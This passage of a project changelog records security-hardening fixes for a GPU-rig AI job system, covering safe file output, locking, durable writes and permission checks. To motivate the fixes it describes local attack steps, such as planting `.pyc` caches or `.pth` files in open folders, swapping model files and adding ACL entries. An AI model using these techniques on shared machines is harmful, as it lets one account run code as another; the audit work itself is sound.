Proof: 16 tests in `tests/test_report_out.py`, **10 fail on the old code**; the other 6 check what must stay true (a successful file matches what's printed, is 0644 with no temp name left; the no-hard-link fallback also never overwrites; the helper's edge cases). 16 deliberate breaks of the new code, **16 caught** (three were missed at first, so tests were tightened: a dangling link or folder must be refused *before* signing, the fallback must give 0644 under a strict umask, a plain refusal after writing must leave no temp file). One older test (`test_scoring_v2.py`) re-used one `--out` name four times; it now uses four names. **Limits:** guards against slips and races on one machine, not against someone who can already write to the folder (the signature is what protects a report's content). Software only.

## The checkers' `--out` never overwrites either (0.5.130, `out-file-v2`)

Code audit, sixty-sixth pass, the follow-up named in 0.5.129's limits. Six read-only checkers can save their result as JSON with `--out`: `site_check`, `a11y_check`, `deps_check`, `vuln_check`, `workflow_check` and `ledger_copy compare`. Shown on 0.5.129 with real runs:

- `a11y_check --out ledger.sqlite3` and `site_check static --out ...` **replaced an existing file** with JSON, exit 0 (one tab-completion slip from the ledger), and an `--out` link **wrote into the file it pointed at**.
- A **typo'd folder crashed with a traceback** after the whole check had run (for `site_check live`, after every request to the site).
- `ledger_copy compare --out x.json` always wrote through **`x.json.partial`**, so a second run (or anything with that name) was overwritten and renamed away, and the result was renamed over a file that appeared meanwhile.
- `deps_check`, `vuln_check` and `workflow_check` already refused an existing name, but a link to nothing got through until after the check, and a write error left a short, broken JSON file.

Now all six check the name **before checking anything** (`out_file.check_new`) and write with `out_file.write_new`: whole under a temporary name of its own, then a hard link that never replaces a name, readable by others (0644). One line, exit 2, when refused:

    not written: site-check.json already exists (a file); pick another --out name or move the
    old one away. Nothing was checked or written.

`app/out_file.py` now imports only the standard library and `app/screen.py`, because the live site check runs on GitHub with **no packages installed** (`site-check.yml`); a test keeps it that way. Printing to the screen without `--out` is unchanged.

Proof: 40 tests in `tests/test_check_out.py` (each checker's real work stubbed, so they're about `--out` only), **39 fail on the old code**; 16 of 16 deliberate breaks caught. **Limits:** same as 0.5.129: guards against slips and races on one machine, not someone who can already write to the folder. FAT folders fall back to an exclusive create, where a power cut can leave a short file. Software only.

## `backup make` never breaks another backup or replaces a file (0.5.131, `backup-make-v2`)

Code audit, sixty-seventh pass: the same "save under a name" question as 0.5.129/0.5.130, asked of the one tool whose output is the most valuable file you have after the ledger. Shown on 0.5.130 with real processes (a 119 MB ledger, two `python -m app.backup make` runs to the same `--out` started a moment apart, six rounds; `docs/BUILD-LOG.md`):

- Every run built its snapshot under one fixed name, `<out>.partial`, and **deleted whatever was there first**: the other run's snapshot, mid-copy. In 3 of 6 rounds **both runs failed** (`backup failed: disk I/O error`) and **no backup was written at all**; in 2 more one crashed with a traceback (`FileNotFoundError`).
- The snapshot got its real name with `os.replace`, so **a file saved at that name while the backup ran was silently replaced** (exit 0).

Now:

- Each run works under a name of its own, `.<out>.<random>.partial`, owner-only from the first byte. It is created and locked (`flock`) under another name and only then renamed, so no other run ever sees it unlocked.
- The finished snapshot gets its real name through `app/out_file.py` `place`: a hard link, which never replaces a name. If a file appeared meanwhile it is kept, and this run says so in one line, exit 2: `... appeared while the backup was being made (another program saved a file there); it was kept as it is. Nothing was written; run again with another name`. On a FAT-formatted USB stick (no hard links) it falls back to an exclusive, owner-only (`0600`) copy, read in chunks.
- Leftovers of a run that was killed (`kill -9`, power cut) are found by that lock: the next `make` to the same name removes a partial file (and its `-journal`) that nobody holds, and leaves alone one a running backup holds. Before, the same cleanup also deleted *live* snapshots.
- The working file is removed on every failure, including a snapshot that fails its own check (it holds every secret the ledger holds).

Same six rounds after: every round one backup (exit 0, printed sha256 = the file on disk, `backup check` passes) and one plain refusal (exit 2); the file saved mid-backup kept as `keep me`.

Proof: 12 tests in `tests/test_backup_make.py` (two real processes at once, a real `kill -9`, a live run's lock, the FAT fallback), **8 fail on the old code**; 14 deliberate breaks of the new code, **13 caught** (the 14th, dropping the "same file?" check between listing and locking a leftover, changes nothing without a deliberate race). **Limits:** advisory `flock`, same machine only; not on Windows (no leftover cleanup there) and not reliable on a network drive. A partial left by a version before 0.5.131 (`<out>.partial`, no dot in front) isn't removed: delete it by hand. Software only.

## `ledger_copy export` keeps its unredacted working file private, never replaces a file (0.5.132, `copy-export-v2`)

Code audit, sixty-eighth pass: the backup fix of 0.5.131, asked of the only other tool that builds a SQLite file under a temporary name. It mattered more here, because until redaction finishes, export's working file **is the whole ledger**. Shown on 0.5.131 with real processes (`docs/BUILD-LOG.md`):

- The working file, `<out>.partial`, was made by SQLite with the usual permissions: **readable by every user on the machine (`0644`)**, while the ledger itself has been owner-only (`0600`) since `secret-file-v1`. It held the hidden-test answer, the job prompt and the AI answer.
- A `kill -9` (or a power cut) mid-export **left it behind**, in the folder you publish copies from. Git didn't ignore that name, so in `prototype/` (the README's own example) a routine `git add -A` would have committed the full ledger to the public repo, which Netlify serves.
- Every run used that one name and deleted it first: two exports to the same `--out` at once crashed each other (in one order **both** crashed and no copy was made), with tracebacks.
- The copy got its real name with a replace, so **a file saved at the name meanwhile was silently replaced** (exit 0). A missing folder was a traceback.

Now:

- The name is checked first: it must not exist in any form (a link to nothing counts) and its folder must exist. Otherwise one line, exit 2, ending `Nothing was written or recorded.`
- Each run builds in a private, locked working file of its own, `.<out>.<random>.partial` (`0600`; SQLite gives its `-journal` the same mode). The helpers moved from `backup.py` into `app/scratch_file.py`, so backups and copies share one implementation.
- The copy becomes readable by others (`0644`, it is meant to be published) **only after** redaction and both checks passed. It gets its real name through `app/out_file.py` `place` (a hard link, never replaces), and only then is the export recorded in the ledger. A file that appeared meanwhile is kept: `... appeared while the copy was being made (another program saved a file there); it was kept as it is. Nothing was recorded; run again with another name`.
- Leftovers of a killed run are removed by the next export to the same name, but only when no live run holds their lock. The old `<out>.partial` name is still removed too, as older versions did.
- `.gitignore` now ignores every working-file name (`*.partial`, its `-journal`/`-wal`/`-shm`, `.*.staging`) anywhere in the repo, as a safety net for all tools that use them.

Same runs after: one copy and one plain refusal in every race (3 paused rounds, 10 unpaused rounds of two real processes started together, no traceback), the file saved mid-export kept as `keep me`, a `kill -9` leftover owner-only and removed by the next export.

Proof: 20 tests in `tests/test_copy_export.py` (the working file and its journal owner-only while they hold the secrets, two real processes at once, a real `kill -9`, git ignoring the names), **17 fail on the old code**; 14 of 14 deliberate breaks of the new code caught. **Limits:** advisory `flock`, same machine only; on Windows a killed run's leftover isn't removed. A copy exported under a strict umask used to stay owner-only and is now always `0644` (it's redacted and meant for sharing). Software only.

## The rig tools' `--out` is checked before anything runs (0.5.133, `rig-out-v1`)

Code audit, sixty-ninth pass: the tools you'll run on the rig in Phase 3 save their results with `--out`, and those results come from runs that take minutes and can't be repeated exactly. Shown on 0.5.132 with real runs (`docs/BUILD-LOG.md`):

- `gpu_run --out reports/run.json` with no `reports/` folder **ran the whole test, then crashed with a traceback** and the report was gone. `gpu_sensors --samples ...` did the same after the whole watch, `hw_inventory` after reading the rig, `phase3_check` after checking every report, and `rehearsal` after enrolling two workers and running all 28 checks against the coordinator.
- A `--out` that was a link to nothing passed the `os.path.exists` check (a dangling link "doesn't exist"), the test ran, and then the tool said "refusing to overwrite": report lost.
- A file saved at the name during the run made the tool refuse at the end, throwing the report away; a write error (full disk) left a short file under the real name, which then blocked the next try.

Now `gpu_run`, `gpu_sensors`, `hw_inventory`, `phase3_check`, `rehearsal` and `repeat_check compare`:

- **check the name before anything runs**: it must not exist in any form (file, folder, link, a link to nothing) and its folder must exist. Otherwise one line, exit 2, ending `Nothing was run or written.` (`hw_inventory`: `read`; `phase3_check` and `compare`: `checked`; `rehearsal` adds `no coordinator was contacted`).
- **write through `app/out_file.py`**: the whole file under a temporary name of its own, then a hard link that never replaces a name. Rig reports are `0644` (they're meant to be handed on); `repeat_check compare` keeps its owner-only `0600`.
- **never lose the result**: if the file still can't be saved at the end (the folder was removed, the disk filled up, a file appeared at the name), the tool says why on stderr and prints the report on screen instead, exit 2. It's printed with ASCII characters only (`\u001b` instead of a raw escape), because a report can hold a stranger's text, such as the tail of a command's output.
- `repeat_check collect --out-dir` also refuses a link to nothing and a missing parent folder before reading the payload.

Same runs after: every bad name refused in 0.0 s, before the test starts; a folder removed mid-test gives exit 2 and the full report on screen; a file saved meanwhile is kept as it is.

Proof: 17 tests in `tests/test_rig_out.py`, **all 17 fail on the old code** (2 of them because the `save_or_show` helper is new, 1 because a report saved under a strict umask is now `0644`); 15 of 15 deliberate breaks of the new code caught. One older test (`test_rehearsal.py`) expected a raw `FileExistsError` from `write_report`; it now expects the plain-language `OutFileError`. **Limits:** guards against slips and races on one machine, not against someone who can already write to the folder; the printed fallback goes to the terminal, so copy it before closing the window. Software only; nothing ran on a GPU.

## `release make` writes whole releases, `verify` vouches for SHA256SUMS (0.5.134, `release-files-v1`)

Code audit, seventieth pass: **the two files `release make` writes, and the one the Stay Safe page's step 1 trusts.** Shown on 0.5.133 with real runs on a 40-file git folder:

```
--out release.json is a link to nothing   -> FileExistsError traceback (exit 1)
SHA256SUMS is a link to nothing           -> traceback after release.json was written; retry: "already exists"
write cut short (4 KB file size limit)    -> OSError traceback; truncated release.json left; retry refused
mod1.py swapped + SHA256SUMS rewritten    -> `sha256sum -c`: all OK; `verify` (no --root): OK, not a word
```

`make` asked only `Path.exists` (which says "no" for a link to nothing), after hashing, and wrote each file straight under its real name. Nothing signs `SHA256SUMS`, and `verify` never looked at it, so a copy rewritten to match a swapped file passed step 1. (Step 2 with `--root` did catch the swapped file itself.)

Now:

- **Every name is checked first**: `release.json`, `SHA256SUMS` and `release.sigs.json` must not exist in any form, `--out` can't be named `SHA256SUMS`, and `--out` can't sit inside a file. A refusal is one line, exit 2, "Nothing was hashed or written." A missing folder is still made, as the example above expects.
- **Both files whole or neither**: each is staged in full under a name of its own and linked into place without replacing anything (`app/out_file.py`). If `SHA256SUMS` can't be placed (a file appeared there, the disk filled up), the `release.json` this run just placed is taken back (only if it's still the same file), so the retry works. Both are 0644 whatever the umask.
- **The signature file** is written the same way: the first signature through `out_file`, later ones staged under a name of their own and swapped in (before, through one shared `release.sigs.json.tmp` that followed a link planted there).
- **`verify` checks `SHA256SUMS`** (next to the manifest, or `--sums`): it must be byte for byte the list `make` writes from the signed manifest. If not, it fails and says how (files with another hash, files not in the release, signed files left out, lines that aren't `hash  file`, much too long), names printed without terminal codes. It never follows a link, never waits on a pipe, and reads at most the expected length plus 64 KiB. A missing `SHA256SUMS` is only a note. The report has `sha256sums` (`match`, `missing` or `differs`) and `files_rule`.

After: the same runs give one-line refusals with nothing written, `File too large. The release was not written` with an empty folder and a working retry, and `FAIL  SHA256SUMS ... is not the signed list of files: 1 listed with another hash (mod1.py)` then `NOT OK`. Proof: 26 tests in `tests/test_release_files.py`, **25 fail on the old code** (the 26th checks a missing folder is still made). 16 deliberate breaks of the new code, **15 caught** (the 16th, printing names in the mismatch message without cleaning them, changes nothing visible because the report printer cleans every line again). **Limits:** a `kill -9` in the moment between placing the two files can leave `release.json` alone (`verify` then notes the missing `SHA256SUMS`); `verify` can only say the checksum file isn't the signed one, not who changed it; this guards one machine's mistakes and races, not someone who can already write to the folder. No real release has been made or signed yet. Software only.

## A saved file survives a power cut (0.5.135, `durable-v1`)

Code audit, seventy-first pass: **what's still on the disk if the power goes a few seconds after a tool says "done".** A file is only safe once two things reach the disk: its bytes and its *name*, which lives in the folder. The tools flushed the bytes, but the ones that swap a file into place (`os.replace`), give it its name (`os.link`, `rename`) or create a key file never flushed the folder. Found on 0.5.134 with a recorder of every name change and flush the code asks the system for (`tests/test_durable.py`; nobody can cut the power in a test):

```
key_rotation rotate          history + new key swapped in, folder never flushed  -> the rotated-away key can come back
secret_file (worker key, pinned coordinator key, first signing key)  folder never flushed -> a new key file can vanish
model_registry pin / download, challenge_pool, meme_gallery add, 2nd release sign  -> same: old file back, or no file
publish_report add           0 of 3 files flushed, index never flushed            -> index can name a period with empty files
ledger (SQLite, WAL)         sync level left to the SQLite build (NORMAL on some) -> last "accepted" results can be lost
```

Now (`app/durable.py`, standard library only):

- **`durable.replace`** swaps the file in, then flushes its folder. Used by key rotation (the history is flushed *before* the key swap, so the disk never holds the new key without the handover that vouches for it, and the crash-recovery "finish the swap" path flushes too), `secret_file.replace`, the model registry, the challenge pool, the gallery, and later release signatures.
- **`secret_file.write_new`** flushes the folder after a new key file; a finished model download flushes its folder after it is linked into place.
- **`publish_report add`** flushes the three period files, the period's folder, then the reports folder after the rename, all before the index changes; the index itself is flushed and swapped in the same way.
- **The ledger** asks SQLite for `synchronous=FULL` on every connection that can write: each commit is on disk before the reply says "accepted". (This build already defaulted to FULL, so nothing gets slower here; the setting protects builds that default to NORMAL.)
- `out_file` (since 0.5.129) now uses the same helper, so there is one rule for every tool. `backup restore` already flushed its folder.

Proof: 16 tests in `tests/test_durable.py`, **12 fail on the old code** (the 4 that pass check the new helper itself). 20 deliberate breaks of the new code (each flush removed, the history flushed after the swap, errors not swallowed, the sync setting dropped), **20 caught**. **Limits:** a flush is a request; a disk or USB stick that lies about having written (cheap drives with write caches do) can still lose data, and some file systems can't flush a folder at all (then the file is saved but not guaranteed; not reported as an error, the same rule `out_file` has kept). No power was actually cut. Software only.

## Who else can read or change `.env` (0.5.136, `env-file-v1`)

Code audit, seventy-second pass: **the settings file itself.** `.env` holds `OPERATOR_TOKEN` (and `SUBMITTER_TOKEN`, or a rig's `BNH_ENROLLMENT_CODE`), and every protection is switched by a line in it. The eighth pass made the ledger and key files owner-only; `.env` was never checked. Found on 0.5.135 with a real second account (`nobody`) on the machine:

```
Quick start (cp + echo >> .env)     .env 0644  -> nobody printed OPERATOR_TOKEN; coordinator started, no warning
.env 0666, rewritten by nobody      TIEBREAK=false, AUDIT_RATE*=0 -> next start: re-checks and tie-breakers off, no warning
no prototype/.env                   python-dotenv also looks in every folder ABOVE the code:
                                    nobody's .env in a shared folder above the clone was loaded (same four lines)
.env is a named pipe                the name check (settings-names-v1) waited forever
```

Now (`app/env_file.py`, called by the `.env` check the coordinator and the worker already run at start), the start is refused, listing every problem with the fix, when:

- `.env` **belongs to another account** ("if you didn't put it there, delete it"). Root-owned is fine.
- **other accounts can change it** (`chmod 600`), or add or swap files in its folder (`chmod go-w <folder>`; a sticky folder like `/tmp` is fine, others can't move your file there). For a link, the real file's folder is checked too.
- **it holds a token or code and other accounts can read it**: `OPERATOR_TOKEN`, `SUBMITTER_TOKEN`, `BNH_ENROLLMENT_CODE`, or an unknown name that looks secret (`..._TOKEN`, `..._PASSWORD`...). Fix: `chmod 600`, then **make a new one**, because others may already have copied it. Empty lines like `OPERATOR_TOKEN=` don't count.
- it is not a regular file, or is over 1 MiB. It is opened once, never waiting on a pipe.

"Other accounts" means people, not bits: group permissions count only when the group has someone besides you in it. Debian and Ubuntu give each user a private group and umask 002, so a clone there is 0775 and that's fine. Messages name settings, never values. The Quick start now copies the example with `install -m 600` (CI runs it word for word and checks the file is 0600).

Proof: 32 tests in `tests/test_env_file.py` (one runs only as root and uses a real second account, as in the table); **19 fail on the old code**, plus the Quick start run. 19 deliberate breaks of the new code (each rule switched off, read and write bits swapped, the sticky exception dropped or widened, the link's folder skipped, the pipe opened blocking, empty values counted as secrets, values put in messages, the private-group test loosened), **19 caught**. **Limits:** python-dotenv has already read the file when the check runs, so the check stops the start rather than un-reading anything; root and anyone running as you can still read everything; a file root owns is trusted; Windows gets only the plain-file check. Software only.

## Who else can change the program and model a rig runs (0.5.137, `run-files-v1`)

Code audit, seventy-third pass: **the files an AI job runs.** Every `llm:generate` job starts a third-party program (`llama-cli`, from `LLAMA_CLI` or `PATH`) on a model file (`MODEL_DIR/<file>`). The worker hashed the model before each run but asked nothing about who else could change either file. Found on 0.5.136 with real accounts (`rigowner` running the worker, `nobody` as the other account), using a fake llama-cli:

```
llama.cpp folder 0777 ("chmod -R 777" / a shared /opt)  nobody replaced llama-cli -> next AI job ran it AS rigowner
                                                          (it listed rigowner's private 0700 folder); no warning
model folder 0777                                         nobody swapped tiny.gguf right after the worker hashed it
                                                          -> the run used nobody's file (answer from ec06faaab5da,
                                                          not the pinned 8bbb76bc378b); no warning
```

Now (`app/run_files.py`), before every AI job and when the worker starts, the program and the model file must pass four rules: the real file (after links) is a regular file; it belongs to you or root; nobody else can change it; and **every folder from `/` down to it**, along the path as written and along the real path behind a link, belongs to you or root and nobody else can add or swap files in it (a sticky folder like `/tmp` is fine). A problem means the job is refused before llama-cli starts, and the rig stops offering AI jobs (at start the worker prints `Note: llm:generate is not offered: run-files-v1: ...` with each fix, usually `chmod go-w <path>`). Group bits count only when the group has someone else in it, as in `env-file-v1`. Paths in messages are printable ASCII only.

Proof: same runs after: both refused with `other users can add or swap files in /srv/llama.cpp/bin, above the llama-cli program; run: chmod go-w /srv/llama.cpp/bin` (and the same for the model), the fake llama-cli never started; after the suggested `chmod go-w`, the job ran and used the pinned model. 20 tests in `tests/test_run_files.py`, **11 fail on the old code** (the other 9 check the new rule itself); they pass as root and as an ordinary account. 15 deliberate breaks of the new code (sticky exception dropped, only the nearest folder checked, link target or link folder skipped, each owner and write check dropped, model never checked, check only at start or only per job, no startup note, links not followed), **15 caught**. **Limits:** guards against *other accounts*, not root or anything running as you; the model is still opened by name after its hash, so you (or root) could swap it in between, which is what re-checks and hidden tests are for; a llama.cpp installed by a different account (a shared Homebrew owned by `linuxbrew`, say) is refused, so use your own copy or a root-installed one. Nothing ran on a GPU.

## Who else can change the Python code that runs (0.5.138, `code-files-v1`)

Code audit, seventy-fourth pass: **the worker's and coordinator's own code.** `env-file-v1` and `run-files-v1` closed `.env`, llama-cli and the model file to other accounts; the Python files themselves, the packages they import and the Python program were still unchecked. Found on 0.5.137 with real accounts (`rigowner` running `demo_worker.py` from a venv, `nobody` as the other account):

```
app/__pycache__ open to others   nobody wrote its own .pyc for app/screen.py -> next start ran it AS rigowner
                                 (it listed rigowner's home folder); app/screen.py untouched, still read-only
venv open to others ("shared")   nobody dropped zz_helper.pth into site-packages -> Python ran its line AS
                                 rigowner at every start; no warning either time
```

Python runs a cached `.pyc` whenever its header matches the source file's time and size, so the code you can read isn't always the code that runs. A `.pth` file in site-packages may hold an `import` line that Python runs at every start. And the same open folder lets anyone replace a package, or certifi's certificate list, which decides whom the worker's https trusts.

Now (`app/code_files.py`), once at start, before the worker reads its key or contacts anyone, and before the coordinator takes the ledger lock:

1. every folder on Python's import path (`sys.path`: the program's folder, the standard library, site-packages) and every folder inside it (hidden ones like `.git` skipped) belongs to you or root and nobody else can add files to it. **The sticky bit doesn't excuse these**: in `/tmp` others can't swap your files, but they can add a new `json.py`;
2. every file in them (code, `.pyc`, `.pth`, shared libraries, data such as certificate lists) belongs to you or root and nobody else can change it;
3. folders above follow `run-files-v1` (sticky ones are fine there);
4. a path entry that doesn't exist yet (Python lists some, like `python313.zip`) can't be created by others;
5. the Python program follows `run-files-v1`, and a venv's `pyvenv.cfg` follows rule 2.

Problems stop the start and say how to fix them: many open files under one folder become one `chmod -R go-w <folder>` line, and files another account owns are listed one by one ("if you didn't put it there, delete it"). Linked folders and files are checked where they point. To check without starting anything: `python -m app.code_files` (exit 1 on a problem). It took about 0.2 s on this machine, both for the rig's venv (about 3,000 files and folders in site-packages) and for a system Python with about 46,000 code files on its path.

Proof: same runs after: the worker stopped with `Stopped: other users on this machine can change code the worker runs (code-files-v1) ... chmod -R go-w /srv/rig/prototype ... zz_helper.pth ... belongs to another user (uid 65534)` before reading a key; after the printed `chmod` and deleting the planted files it started and went on to contact the coordinator. 32 tests in `tests/test_code_files.py`; **the 2 start-up tests fail on the old worker and coordinator** (the other 30 check the new rule itself, one with the real `nobody` account when run as root). 21 deliberate breaks of the new code (sticky allowed on code folders, files or file owners not checked, subfolders not walked, hidden folders walked, links not followed, missing entries skipped or sticky-excused, folders above skipped, `pyvenv.cfg`, program or archives skipped, planted files folded away, no size cap, control characters shown, group bits ignored, remembering a failed check, not remembering a clean one, the worker or the coordinator not checking), **21 caught**. **Limits:** it runs after Python has started, so code already planted has run once; it finds the open door and stops before keys and work, it can't undo that run (close the door, and make new keys if others really had access). Start only, not before every job. Only the worker and coordinator check; the one-off operator tools don't (since 0.5.190, every program that opens a private key or sends the operator token checks too: `code-before-keys-v1`). Guards against *other accounts*, not root or anything running as you. Nothing ran on a GPU.

CI note: GitHub's runner ships its Python (`/opt/hostedtoolcache/...`) open to other accounts, so the first CI run after this change refused to start the coordinator and the worker. `prototype-ci.yml` now closes that Python with `sudo chmod go-w` (after installing packages) and runs `python -m app.code_files` as its own step. The next CI runs showed one more thing: the tests reopened 31 files, because Python writes new `.pyc` caches while importing and new files under the runner's Python come out writable by others even with `umask 022`. The test step now sets `PYTHONDONTWRITEBYTECODE=1`, and the self-test lists every path if it fails. If the check keeps coming back on your machine after you ran its `chmod`, new files there are being made open: try `umask 022` in your shell profile.

## Access lists the permission bits don't show (0.5.139, `acl-v1`)

Code audit, seventy-fifth pass: **Linux access lists (ACLs).** `env-file-v1`, `run-files-v1` and `code-files-v1` read the nine `rwxrwxrwx` bits and forgive the group bits when the group holds only the owner (Debian and Ubuntu give each account a private group). Linux has a second way to grant access, `setfacl -m u:someone:rw <file>`, which `ls -l` shows only as a `+`; once a file has a list, its group bits become the list's *mask*. Found on 0.5.138 with real accounts (`rigowner`, private group; `nobody`):

```
setfacl -m u:nobody:rwx  llama-cli folder   nobody put a file next to llama-cli         all three checks:
setfacl -m u:nobody:rw   tiny.gguf          nobody changed the model file               "no problems"
setfacl -m u:nobody:rw   .env               nobody appended OPERATOR_TOKEN=x
setfacl -d -m u:nobody:rwx app/             the .pyc Python wrote there next was changeable by nobody, despite umask 022
```

Now (`app/acl.py`, used by `env_file` and `code_files`): when a file's group bits hold the bit being checked and its group is private, its access list (`system.posix_acl_access`) is read, and an entry for an account other than the owner, you or root, or for a group with someone else in it, counts as "other users can change (or read) it" after the mask. A list that can't be read or decoded counts as open. Code folders also may not carry a default list (`system.posix_acl_default`) that would give other accounts write access to new files; the message says `setfacl -k <folder>` (or `setfacl -R -k` when many). The existing fixes work for access lists: `chmod go-w` (or `chmod 600`) lowers the mask, which takes the extra write (or read) away from every entry on the list.

Proof: same runs after: all four cases refused with their usual message; after running the printed `chmod go-w`, `chmod 600` and `setfacl -k`, `nobody` could no longer write any of them and every check was clean. 27 tests in `tests/test_acl.py`; the 6 end-to-end ones fail on the old code, 2 use real `setfacl` on disk (skipped where it is missing). 20 deliberate breaks (mask ignored, default other/group ignored, version, length and size unchecked, all read errors swallowed, stranger or owner miscounted, named groups ignored, failing open, read check using write, list always read, default list never read, code files or folders not checking, no folding, wrong path read), **20 caught**. Start-up time of the code check: about 0.2 s, the same as before within noise. CI's close step now counts the access lists under the runner's Python (printed in the log) and removes them before `chmod`.

**Limits:** Linux POSIX ACLs only. NFSv4 access lists (some network drives), macOS (`chmod +a`) and Windows keep their own and are not read. Same as the three checks it fixes: other *accounts* only, not root or anything running as you. Nothing ran on a GPU.

## One worker per rig key at a time (0.5.148, `worker-lock-v1`)

Code audit, seventy-sixth pass: **the same rig started twice.** The worker stops when the queue is empty ("No queued jobs."), so a rig owner naturally starts it over and over: cron every minute, a `while true` loop, a systemd timer, or a second terminal. An AI job can run for minutes, so the next start often lands while the last run is still busy. Nothing stopped that, and the coordinator hands one rig id as many leases as it asks for.

Shown on 0.5.147 with a real uvicorn coordinator, the real worker and a fake llama-cli that logs every run (card 0, 3 s each): after enrolling `rig-a`, two runs of it started together. Both were given AI jobs and **two llama-cli runs were on card 0 at the same moment** (log: `start 839 ...93.60 card=0`, `start 841 ...93.62 card=0`). On a real rig that is two copies of the model in one card's memory: the second fails to load or both crawl and time out, the leases run out, and the coordinator sees one rig with two jobs at once. The model files a rig reports with each request (`rig-fit-v1`) also flip between whatever each run last said.

Now (`app/worker_lock.py`): the worker holds an exclusive lock on `<key file>.lock` (default `data/worker-<id>.key.lock`) from before its first request until it exits. A second run with the same key **stops at once, before contacting the coordinator**, with exit code **2** and:

    Stopped: another worker with this key is already running on this machine (process 910,
    started 2026-12-11T18:12:53Z). Nothing was done; this run is skipped. Two at once would put
    two AI jobs on the same card. If you start the worker from cron or a loop, this is normal
    while the last run is still busy. Lock file: data/worker-rig-a.key.lock (worker-lock-v1)

It never waits in line: a queue of waiting runs would all pile onto the card the moment the first one finished. For cron, exit 2 means "skipped this turn". The lock file is owner-only, never followed through a planted link, refused if it isn't a plain file of yours that only you can change, and its folder is made (or must already be) owner-only. Only a strict `pid=... since=...` note is ever printed from it. llama-cli and other child programs never hold it (close-on-exec), and the operating system drops it when the worker ends for any reason, `kill -9` included, so a crash never locks the rig out. Rigs with their own keys (one per card) don't block each other.

Proof: the same run after: one run took the jobs one at a time, the other printed the message above and exited 2 having sent nothing; the log shows one llama-cli at a time. 15 tests in `tests/test_worker_lock.py`; the **4 that run the worker fail on the old code** (including the real-process run above, kept as a test: real uvicorn, real worker processes, a fake llama-cli that also checks it doesn't hold the lock); the other 11 check the lock itself (another process and the same process refused, different keys fine, freed after SIGTERM and `kill -9`, owner-only file and folder, planted link, pipe, file or folder others can change, a hostile note never printed). 12 deliberate breaks of the new code (shared lock, links followed, no file or folder checks, raw note printed, one lock for every key, no note, exit 1 instead of 2, lock dropped before the work, never released, unsafe file ignored, close-on-exec removed): **11 caught**; the 12th changes nothing, because Python opens every file close-on-exec already (the flag stays as a second fence).

**Limits:** advisory `flock`, same machine only; no lock on Windows; not reliable for a key file on a network drive. Two workers with *different* keys pointed at the same card (`LLM_VK_DEVICE` the same, or unset on both on a two-card box) are not stopped by this; the card lock below (0.5.149, `card-lock-v1`) does that. A copy of the key file under another name is another lock. Nothing ran on a GPU.

## One AI worker per GPU card (0.5.149, `card-lock-v1`)

Code audit, seventy-seventh pass: **two rigs with their own keys on one card.** The key lock above stops the *same* rig running twice. It doesn't stop `rig-a` and `rig-b` both set to `LLM_VK_DEVICE=0` (a copy-pasted `.env`), or both with it unset on the two-card box, where llama.cpp picks the card itself.

Shown on 0.5.148 with a real uvicorn coordinator, two real workers with their own keys and a fake llama-cli that logs each run (1.5 s each, 4 AI jobs): both rigs took jobs and **two llama-cli runs were on the same card at the same moment, twice** (card 0: runs at 0.00 s and 0.01 s, then 1.54 s and 1.55 s; the same with both unset). On a 4 GB RX 470 that's two copies of the model in one card's memory.

Now (`app/card_lock.py`): a worker that will offer AI jobs on a GPU holds a lock for its card from before its first request until it exits.

- `LLM_VK_DEVICE=N` locks `card-N.lock`. Rigs on different cards don't block each other.
- `LLM_VK_DEVICE` unset means "llama.cpp may use any card", so it locks **every card**: it can't start beside any card's rig, and no card's rig can start beside it.
- A rig that can't run AI jobs, or runs them on the CPU (`LLM_GPU_LAYERS=0`), locks nothing.

A second rig for a busy card **stops at once, before contacting the coordinator**, with exit code **2** (like a busy key) and:

    Stopped: another worker on this machine is already using card 0 (process 1881, started
    2026-12-11T19:19:10Z). Nothing was done; this run is skipped. Two AI jobs on one card don't
    fit in its memory. Give each rig its own card (LLM_VK_DEVICE=0 for one, LLM_VK_DEVICE=1 for
    the next); if they already have their own, this is normal while the other run is busy.
    Lock file: /home/you/.local/state/bnh/cards/card-0.lock (card-lock-v1)

(A real message from this machine; only the lock folder is shown as the default one.)

The locks live in **one folder per account**, the same for every rig whatever folder it runs from: `~/.local/state/bnh/cards`, or `BNH_CARD_LOCK_DIR` (an absolute path; leave it unset normally). What a run offers the coordinator is decided once, under the lock, so a model pinned a second later can't add AI jobs to a run that holds no card. The files follow the key lock's rules: owner-only folder and files, no planted links or pipes, nothing others can change, only a strict `pid=... since=...` note ever printed, never held by llama-cli, dropped by the OS on any exit (`kill -9` tested).

Proof: the same run after: one rig did the 4 jobs one at a time (0.00, 1.54, 3.08, 4.61 s), the other printed the message above and exited 2 having sent nothing. Two rigs on cards 0 and 1 both run. 31 tests in `tests/test_card_lock.py`; **7 fail on the old worker**, including all 3 real-process runs (both on card 0, both unset, one on card 0 and one unset). 15 deliberate breaks of the new code (card rig locks every card, unset rig locks shared or nothing, one file for all cards, no folder check, links followed, raw note printed, busy card never named, relative folder accepted, setting ignored, CPU-only or no-AI rig still locks, offers decided again after the lock, lock dropped before the work, exit 1): **15 caught**. The test run keeps its locks in a folder of its own (`tests/conftest.py`), never the real one.

**Limits:** advisory `flock`, same machine **and same Linux account** only (rigs under two accounts each have their own folder; give them separate cards). Card numbers are Vulkan's (`LLM_VK_DEVICE`), not the sysfs `card0`/`card1` names `gpu_run` uses. A `GGML_VK_VISIBLE_DEVICES` set by hand isn't read (unset `LLM_VK_DEVICE` already locks every card, the safe side). (Since 0.5.150 `repeat_check collect` and `gpu_run` take the card lock too; see the next section.) No lock on Windows. Nothing ran on a GPU.

## Repeat checks and recordings take the card lock too (0.5.150, `card-lock-v2`)

The lead from 0.5.149. The card lock stopped two *workers* sharing a card, but two rig tools also put work on a card and took no lock:

- **`python -m app.repeat_check collect`** runs llama-cli N times exactly like a worker. Run beside a worker on the same card, that's two copies of the model in one 4 GB card.
- **`python -m app.gpu_run`** runs a test command and reads every card's sensors to say which card did the work. Run while a worker used the *other* card, it reported "other cards were busy too" or "the test most likely ran on the other card", which is the one answer it exists to get right.

Shown on 0.5.149 by the new tests: with card 0 held by another process, `repeat_check collect` ran llama-cli anyway, and a fake llama-cli that tried both cards from its own process during the run found **both free**; `gpu_run` ran its test with any card held.

Now:

- `repeat_check collect` follows the **worker's rule**: `LLM_VK_DEVICE=N` locks card N, unset locks every card, `LLM_GPU_LAYERS=0` (CPU only) locks nothing. Taken after the job is checked and before the answers folder is made; held until `repeat-runs.json` is written; freed on any exit.
- `gpu_run` locks **every card**: its `card0`/`card1` names are sysfs names that don't reliably match Vulkan's numbers, and its readings of every card are the point of the recording. Taken after the quick checks, before any file is hashed or the test starts; held until the test has ended.
